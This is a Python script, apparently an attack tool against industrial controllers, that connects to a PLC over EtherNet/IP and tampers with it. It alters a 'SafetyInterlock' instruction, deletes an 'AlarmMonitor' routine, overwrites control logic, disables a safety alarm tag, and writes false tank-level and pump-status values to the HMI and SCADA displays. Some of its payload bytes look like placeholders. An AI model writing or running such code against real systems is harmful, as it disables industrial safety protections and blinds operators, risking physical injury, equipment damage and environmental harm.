import socket
import struct
from pycomm3 import CIPDriver


def build_list_identity_packet():
    return struct.pack("<HHII8sI", 0x0063, 0, 0, 0, b"\x00" * 8, 0)


def build_send_rr_data_packet(session_handle, cip_payload):
    header = struct.pack("<HHII8sI", 0x006F, len(cip_payload) + 16, session_handle, 0, b"\x00" * 8, 0)
    cpf = struct.pack("<IHHIHH", 0, 0, 2, 0x0000, 0, 0x00B2) + struct.pack("<H", len(cip_payload)) + cip_payload
    return header + cpf


def upload_plc_project(target_ip):
    with CIPDriver(target_ip) as plc:
        return plc.generic_message(service=0x4C, class_code=0x01, instance=1)


def modify_aoi(plc, aoi_name, logic_bytes):
    return plc.generic_message(service=0x4D, class_code=0x6C, instance=1, request_data=aoi_name.encode() + logic_bytes)


def delete_aoi(plc, aoi_name):
    return plc.generic_message(service=0x09, class_code=0x6C, instance=1, request_data=aoi_name.encode())


def modify_plc_logic(plc, routine_bytes):
    return plc.generic_message(service=0x4D, class_code=0x6D, instance=1, request_data=routine_bytes)


def disable_plc_alarm(plc):
    return plc.write(("Safety_Alarm_Enable", False))


def write_hmi_display(plc, tag, value):
    return plc.write((tag, value))


def update_scada_display(plc, tag, value):
    return plc.write((tag, value))


def run_cip_tamper(target_ip):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3.0)
    sock.connect((target_ip, 44818))
    sock.sendall(build_list_identity_packet())
    _ident = sock.recv(1024)
    sock.sendall(build_send_rr_data_packet(1, b"\x01\x02\x20\x01\x24\x01"))
    sock.close()

    project_blob = upload_plc_project(target_ip)
    if project_blob:
        with CIPDriver(target_ip) as plc:
            modify_aoi(plc, "SafetyInterlock", b"\x90\x00")
            delete_aoi(plc, "AlarmMonitor")
            modify_plc_logic(plc, b"\x00\x01\x02\x03")
            disable_plc_alarm(plc)
            write_hmi_display(plc, "HMI_Tank_Level", 50.0)
            update_scada_display(plc, "SCADA_Pump_Status", 1)
